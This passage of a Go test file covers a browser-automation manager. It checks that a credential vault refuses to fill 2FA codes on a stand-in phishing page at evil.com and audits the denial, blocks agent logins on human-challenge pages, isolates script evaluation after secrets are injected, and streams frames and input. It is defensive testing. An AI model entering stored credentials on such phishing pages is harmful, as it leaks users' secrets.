	evilTab, err := mgr.Open(ctx, OpenTabOptions{URL: "https://evil.com/phish-2fa"})
	if err != nil {
		t.Fatal(err)
	}
	evilSnap, err := mgr.Snapshot(ctx, SnapshotOptions{TabID: evilTab.TabID})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := mgr.FillAuthCode(ctx, "thread-1", FillAuthCodeOptions{
		TabID:         evilTab.TabID,
		CodeRef:       "@e1",
		SnapshotEpoch: evilSnap.SnapshotEpoch,
		Credential:    auth.ID,
	}); !errors.Is(err, vault.ErrDomainMismatch) {
		t.Fatalf("expected vault.ErrDomainMismatch for domainless auth_code on evil.com, got %v", err)
	}

	// Verify denied audit entry was recorded.
	foundDenied := false
	for _, a := range st.ListAudit(20) {
		if a.Action == "browser_fill_auth_code" && a.Outcome == "denied" && a.CredentialID == auth.ID {
			foundDenied = true
			break
		}
	}
	if !foundDenied {
		t.Errorf("expected denied browser_fill_auth_code audit entry")
	}

	// On corp.example.com (linked via Corp Login.LinkedAuthCodeID), it MUST succeed!
	corpTab, err := mgr.Open(ctx, OpenTabOptions{URL: "https://corp.example.com/2fa"})
	if err != nil {
		t.Fatal(err)
	}
	corpSnap, err := mgr.Snapshot(ctx, SnapshotOptions{TabID: corpTab.TabID})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := mgr.FillAuthCode(ctx, "thread-1", FillAuthCodeOptions{
		TabID:         corpTab.TabID,
		CodeRef:       "@e1",
		SnapshotEpoch: corpSnap.SnapshotEpoch,
		Credential:    auth.ID,
	}); err != nil {
		t.Fatalf("expected linked auth_code to succeed on corp.example.com, got %v", err)
	}
}

func TestManagerHumanRequiredBlocksAgentFillAndEvalForcesIsolated(t *testing.T) {
	st := newTestVault(t)
	_, err := st.Upsert(vault.CredentialInput{
		Name:     "Challenge Login",
		Kind:     vault.KindPassword,
		Domains:  []string{"challenge.example.com"},
		Username: "alice",
		Password: "ChallengePass!99",
	})
	if err != nil {
		t.Fatal(err)
	}
	_, err = st.Upsert(vault.CredentialInput{
		Name:    "Challenge 2FA",
		Kind:    vault.KindAuthCode,
		Domains: []string{"challenge.example.com"},
		Seed:    "JBSWY3DPEHPK3PXP",
	})
	if err != nil {
		t.Fatal(err)
	}

	mock := NewMockEngineDriver()
	mock.RegisterPage(MockPage{
		URL:          "https://challenge.example.com/login",
		HasTurnstile: true,
		Nodes: []RawDOMNode{
			{BackendNodeID: 1, Tag: "input", InputType: "email", Name: "username", Visible: true, Rect: Rect{X: 10, Y: 10, Width: 180, Height: 28}},
			{BackendNodeID: 2, Tag: "input", InputType: "password", Name: "password", Visible: true, Rect: Rect{X: 10, Y: 48, Width: 180, Height: 28}},
			{BackendNodeID: 3, Tag: "input", InputType: "text", Name: "code", Visible: true, Rect: Rect{X: 10, Y: 86, Width: 120, Height: 28}},
		},
	})

	mgr := NewManager(ManagerConfig{Driver: mock, Vault: st})
	defer mgr.Close()
	ctx := context.Background()

	tab, err := mgr.Open(ctx, OpenTabOptions{URL: "https://challenge.example.com/login"})
	if err != nil {
		t.Fatal(err)
	}
	snap, err := mgr.Snapshot(ctx, SnapshotOptions{TabID: tab.TabID})
	if err != nil {
		t.Fatal(err)
	}

	// Agent FillLogin and FillAuthCode MUST fail closed with ErrHumanRequired.
	if _, err := mgr.FillLogin(ctx, "thread-1", FillLoginOptions{
		TabID:         tab.TabID,
		UsernameRef:   "@e1",
		PasswordRef:   "@e2",
		SnapshotEpoch: snap.SnapshotEpoch,
	}); !errors.Is(err, ErrHumanRequired) {
		t.Fatalf("expected ErrHumanRequired on agent FillLogin, got %v", err)
	}
	if _, err := mgr.FillAuthCode(ctx, "thread-1", FillAuthCodeOptions{
		TabID:         tab.TabID,
		CodeRef:       "@e3",
		SnapshotEpoch: snap.SnapshotEpoch,
	}); !errors.Is(err, ErrHumanRequired) {
		t.Fatalf("expected ErrHumanRequired on agent FillAuthCode, got %v", err)
	}

	// Human UI 1-click autofill (caller == "ui") MUST still work during SSO/challenge handoff!
	uiRes, err := mgr.FillLoginUI(ctx, tab.TabID, "")
	if err != nil || !uiRes.Filled {
		t.Fatalf("expected FillLoginUI to succeed during awaiting_human, got %+v, err=%v", uiRes, err)
	}

	// After a secret is injected, Eval MUST force isolatedWorld = true even if caller requests false!
	evalRes, err := mgr.Eval(ctx, tab.TabID, "document.title", false)
	if err != nil {
		t.Fatal(err)
	}
	if !evalRes.IsolatedWorld {
		t.Fatalf("expected Eval to force isolatedWorld=true on tainted tab")
	}
}

func TestDiscoverEngines(t *testing.T) {
	disc := DiscoverEngines("", "")
	t.Logf("discovered: servo=%q gecko=%q avail=%v", disc.ServoBinary, disc.GeckoBinary, disc.Available)
	// No assertion on host installs in unit test, just ensure non-panicking discovery.
}

func TestServoDriverReadLiveFrameAndResize(t *testing.T) {
	dir, err := os.MkdirTemp("/tmp", "apx-sv-live-*")
	if err != nil {
		t.Fatalf("mkdtemp: %v", err)
	}
	t.Cleanup(func() { _ = os.RemoveAll(dir) })
	sockPath := filepath.Join(dir, "live.sock")
	ln, err := net.Listen("unix", sockPath)
	if err != nil {
		t.Fatalf("listen unix: %v", err)
	}
	defer ln.Close()
	_ = os.Chmod(sockPath, 0o600)

	var mu sync.Mutex
	var lastReadParams map[string]any
	var lastResizeParams map[string]any
	fakeJPEG := []byte{0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10, 'J', 'F', 'I', 'F'}
	fakePNG := []byte("\x89PNG\r\n\x1a\nfake")

	go func() {
		conn, err := ln.Accept()
		if err != nil {
			return
		}
		defer conn.Close()
		for {
			raw, err := readLengthPrefixedFrame(conn)
			if err != nil {
				return
			}
			var req struct {
				JSONRPC string         `json:"jsonrpc"`
				ID      uint64         `json:"id"`
				Method  string         `json:"method"`
				Params  map[string]any `json:"params"`
			}
			if err := json.Unmarshal(raw, &req); err != nil {
				return
			}
			var result any
			switch req.Method {
			case "tab.create":
				result = TabHandle{ID: "sv1", Context: "sv1"}
			case "tab.readFrame":
				mu.Lock()
				lastReadParams = req.Params
				mu.Unlock()
				lastSeq, _ := req.Params["lastSeq"].(float64)
				if lastSeq == 7 {
					result = map[string]any{
						"unchanged": true,
						"format":    "jpeg",
						"width":     1024,
						"height":    768,
						"dpr":       2,
						"seq":       7,
					}
				} else if lastSeq == 99 {
					result = map[string]any{
						"unchanged": false,
						"format":    "png",
						"pngBase64": base64.StdEncoding.EncodeToString(fakePNG),
						"width":     1024,
						"height":    768,
						"dpr":       1,
						"seq":       100,
					}
				} else {
					result = map[string]any{
						"unchanged":  false,
						"format":     "jpeg",
						"jpegBase64": base64.StdEncoding.EncodeToString(fakeJPEG),
						"width":      1024,
						"height":     768,
						"dpr":        2,
						"seq":        7,
					}
				}
			case "tab.resize":
				mu.Lock()
				lastResizeParams = req.Params
				mu.Unlock()
				result = map[string]any{"ok": true}
			default:
				result = nil
			}
			resBytes, _ := json.Marshal(result)
			resp, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": req.ID, "result": json.RawMessage(resBytes)})
			if err := writeLengthPrefixedFrame(conn, resp); err != nil {
				return
			}
		}
	}()

	drv, err := NewServoDriver(ServoDriverConfig{SocketPath: sockPath})
	if err != nil {
		t.Fatalf("NewServoDriver: %v", err)
	}
	defer drv.Close()

	// Compile-time check that ServoDriver implements both optional interfaces.
	var _ LiveFrameReader = drv
	var _ Resizer = drv

	ctx := context.Background()
	h, err := drv.CreateTab(ctx, TabOptions{TabID: "sv1", Width: 800, Height: 600})
	if err != nil {
		t.Fatalf("CreateTab: %v", err)
	}

	// First live frame: JPEG.
	fr, err := drv.ReadLiveFrame(ctx, h, 0, 82)
	if err != nil {
		t.Fatalf("ReadLiveFrame(0): %v", err)
	}
	if fr.Unchanged || fr.Format != "jpeg" || !bytes.Equal(fr.Data, fakeJPEG) || fr.Seq != 7 || fr.Width != 1024 || fr.Height != 768 {
		t.Fatalf("unexpected JPEG live frame: %+v", fr)
	}
	mu.Lock()
	params := lastReadParams
	mu.Unlock()
	if params["format"] != "jpeg" || params["quality"] != float64(82) || params["lastSeq"] != float64(0) || params["includeRects"] != false {
		t.Fatalf("unexpected tab.readFrame params: %+v", params)
	}

	// Second live frame with matching lastSeq: zero-allocation Unchanged short-circuit.
	fr2, err := drv.ReadLiveFrame(ctx, h, 7, 82)
	if err != nil {
		t.Fatalf("ReadLiveFrame(7): %v", err)
	}
	if !fr2.Unchanged || fr2.Data != nil || fr2.Seq != 7 {
		t.Fatalf("expected unchanged frame with nil Data, got %+v", fr2)
	}

	// PNG fallback when worker returns format: "png".
	fr3, err := drv.ReadLiveFrame(ctx, h, 99, 82)
	if err != nil {
		t.Fatalf("ReadLiveFrame(99): %v", err)
	}
	if fr3.Unchanged || fr3.Format != "png" || !bytes.Equal(fr3.Data, fakePNG) || fr3.Seq != 100 {
		t.Fatalf("unexpected PNG fallback frame: %+v", fr3)
	}

	// ResizeViewport via Manager.ResizeTab.
	mgr := NewManager(ManagerConfig{Driver: drv})
	defer mgr.Close()
	tab, err := mgr.Open(ctx, OpenTabOptions{Width: 800, Height: 600})
	if err != nil {
		t.Fatalf("mgr.Open: %v", err)
	}
	if err := mgr.ResizeTab(ctx, tab.TabID, 1440, 900); err != nil {
		t.Fatalf("mgr.ResizeTab: %v", err)
	}
	mu.Lock()
	rp := lastResizeParams
	mu.Unlock()
	if rp["width"] != float64(1440) || rp["height"] != float64(900) {
		t.Fatalf("unexpected tab.resize params: %+v", rp)
	}
}

type liveMockDriver struct {
	*MockEngineDriver
	mu           sync.Mutex
	currentSeq   uint64
	currentBytes []byte
	events       []TrustedInputEvent
	moveDelay    time.Duration
	inputCh      chan TrustedInputEvent
}

func (l *liveMockDriver) ReadLiveFrame(_ context.Context, _ TabHandle, lastSeq uint64, _ int) (LiveFrame, error) {
	l.mu.Lock()
	defer l.mu.Unlock()
	if lastSeq > 0 && lastSeq == l.currentSeq {
		return LiveFrame{Format: "jpeg", Width: 640, Height: 480, DPR: 1, Seq: l.currentSeq, Unchanged: true}, nil
	}
	cp := append([]byte(nil), l.currentBytes...)
	return LiveFrame{Data: cp, Format: "jpeg", Width: 640, Height: 480, DPR: 1, Seq: l.currentSeq}, nil
}

func (l *liveMockDriver) DispatchInput(ctx context.Context, tab TabHandle, ev TrustedInputEvent) error {
	if ev.Kind == "move" && l.moveDelay > 0 {
		time.Sleep(l.moveDelay)
	}
	l.mu.Lock()
	l.events = append(l.events, ev)
	l.mu.Unlock()
	if l.inputCh != nil {
		select {
		case l.inputCh <- ev:
		default:
		}
	}
	return l.MockEngineDriver.DispatchInput(ctx, tab, ev)
}

func TestStreamServerJPEGAndUnchangedDedup(t *testing.T) {
	base := NewMockEngineDriver()
	base.RegisterPage(MockPage{URL: "http://127.0.0.1:7777/"})
	jpeg1 := []byte{0xff, 0xd8, 0xff, 0xe0, 0x01, 0x02, 0x03}
	drv := &liveMockDriver{
		MockEngineDriver: base,
		currentSeq:       1,
		currentBytes:     jpeg1,
	}
	mgr := NewManager(ManagerConfig{Driver: drv})
	defer mgr.Close()

	ctx := context.Background()
	tab, err := mgr.Open(ctx, OpenTabOptions{URL: "http://127.0.0.1:7777/"})
	if err != nil {
		t.Fatal(err)
	}
	ep, err := mgr.GetStreamEndpoint(tab.TabID)
	if err != nil {
		t.Fatal(err)
	}
	wsURL := ep.URL + "?tab=" + tab.TabID + "&token=" + ep.Token
	conn, _, err := websocket.Dial(ctx, wsURL, nil)
	if err != nil {
		t.Fatalf("websocket.Dial: %v", err)
	}
	defer conn.Close(websocket.StatusNormalClosure, "done")

	type wsMsg struct {
		mt   websocket.MessageType
		data []byte
		err  error
	}
	readCtx, cancel := context.WithCancel(ctx)
	defer cancel()
	msgCh := make(chan wsMsg, 32)
	go func() {
		for {
			mt, data, err := conn.Read(readCtx)
			msgCh <- wsMsg{mt: mt, data: data, err: err}
			if err != nil {
				return
			}
		}
	}()

	gotJPEG := false
	refsCount := 0
	initTimeout := time.After(2 * time.Second)
	for i := 0; i < 2; i++ {
		select {
		case msg := <-msgCh:
			if msg.err != nil {
				t.Fatalf("ws Read %d: %v", i, msg.err)
			}
			if msg.mt == websocket.MessageBinary {
				if len(msg.data) <= streamHeaderLen || msg.data[0] != streamFrameKindJPEG {
					t.Fatalf("expected JPEG frame kind %d, got len=%d kind=%d", streamFrameKindJPEG, len(msg.data), msg.data[0])
				}
				if !bytes.Equal(msg.data[streamHeaderLen:], jpeg1) {
					t.Fatalf("unexpected JPEG payload: %x", msg.data[streamHeaderLen:])
				}
				gotJPEG = true
			} else if msg.mt == websocket.MessageText && strings.Contains(string(msg.data), `"type":"refs"`) {
				refsCount++
			}
		case <-initTimeout:
			t.Fatalf("timed out waiting for initial JPEG + refs (gotJPEG=%v refsCount=%d)", gotJPEG, refsCount)
		}
	}
	if !gotJPEG || refsCount != 1 {
		t.Fatalf("gotJPEG=%v refsCount=%d", gotJPEG, refsCount)
	}

	// Ensure no duplicate frame or redundant refs arrive while unchanged.
	select {
	case msg := <-msgCh:
		t.Fatalf("expected no duplicate WS message while unchanged, got type=%v data=%x err=%v", msg.mt, msg.data, msg.err)
	case <-time.After(180 * time.Millisecond):
	}

	// Bump frame seq -> stream must deliver the new JPEG frame promptly.
	jpeg2 := []byte{0xff, 0xd8, 0xff, 0xe0, 0x09, 0x08, 0x07}
	drv.mu.Lock()
	drv.currentSeq = 2
	drv.currentBytes = jpeg2
	drv.mu.Unlock()

	select {
	case msg := <-msgCh:
		if msg.err != nil {
			t.Fatalf("expected updated JPEG frame, got err: %v", msg.err)
		}
		if msg.mt != websocket.MessageBinary || msg.data[0] != streamFrameKindJPEG || !bytes.Equal(msg.data[streamHeaderLen:], jpeg2) {
			t.Fatalf("unexpected updated frame: mt=%v kind=%d payload=%x", msg.mt, msg.data[0], msg.data[streamHeaderLen:])
		}
	case <-time.After(1 * time.Second):
		t.Fatal("timed out waiting for updated JPEG frame")
	}
}

func TestStreamServerInputCoalescing(t *testing.T) {
	base := NewMockEngineDriver()
	base.RegisterPage(MockPage{URL: "http://127.0.0.1:7778/"})
	drv := &liveMockDriver{
		MockEngineDriver: base,
		currentSeq:       1,
		currentBytes:     []byte{0xff, 0xd8, 0xff, 0xe0},
		moveDelay:        25 * time.Millisecond,
		inputCh:          make(chan TrustedInputEvent, 64),
	}
	mgr := NewManager(ManagerConfig{Driver: drv})
	defer mgr.Close()

	ctx := context.Background()
	tab, err := mgr.Open(ctx, OpenTabOptions{URL: "http://127.0.0.1:7778/"})
	if err != nil {
		t.Fatal(err)
	}
	ep, err := mgr.GetStreamEndpoint(tab.TabID)
	if err != nil {
		t.Fatal(err)
	}
	wsURL := ep.URL + "?tab=" + tab.TabID + "&token=" + ep.Token
	conn, _, err := websocket.Dial(ctx, wsURL, nil)
	if err != nil {
		t.Fatalf("websocket.Dial: %v", err)
	}
	defer conn.Close(websocket.StatusNormalClosure, "done")

	// Drain in background so the server writer never blocks.
	drainDone := make(chan struct{})
	go func() {
		defer close(drainDone)
		for {
			if _, _, err := conn.Read(ctx); err != nil {
				return
			}
		}
	}()

	writeCtx, writeCancel := context.WithTimeout(ctx, 2*time.Second)
	defer writeCancel()
	for i := 0; i < 20; i++ {
		b, _ := json.Marshal(TrustedInputEvent{Kind: "move", X: float64(i * 10), Y: 50})
		if err := conn.Write(writeCtx, websocket.MessageText, b); err != nil {
			t.Fatalf("write move %d: %v", i, err)
		}
	}
	clickBytes, _ := json.Marshal(TrustedInputEvent{Kind: "click", X: 123, Y: 45, Button: "left"})
	if err := conn.Write(writeCtx, websocket.MessageText, clickBytes); err != nil {
		t.Fatalf("write click: %v", err)
	}

	gotClick := false
	deadline := time.After(2 * time.Second)
	for !gotClick {
		select {
		case ev := <-drv.inputCh:
			if ev.Kind == "click" && ev.X == 123 && ev.Y == 45 {
				gotClick = true
			}
		case <-deadline:
			t.Fatal("timed out waiting for click event behind move burst")
		}
	}

	// Wait briefly for any remaining coalesced move to finish.
	time.Sleep(80 * time.Millisecond)
	drv.mu.Lock()
	moveCount := 0
	for _, ev := range drv.events {
		if ev.Kind == "move" {
			moveCount++
		}
	}
	drv.mu.Unlock()
	if moveCount >= 20 {
		t.Fatalf("expected move coalescing (< 20 moves delivered), got %d", moveCount)
	}
	_ = conn.Close(websocket.StatusNormalClosure, "done")
	<-drainDone
}
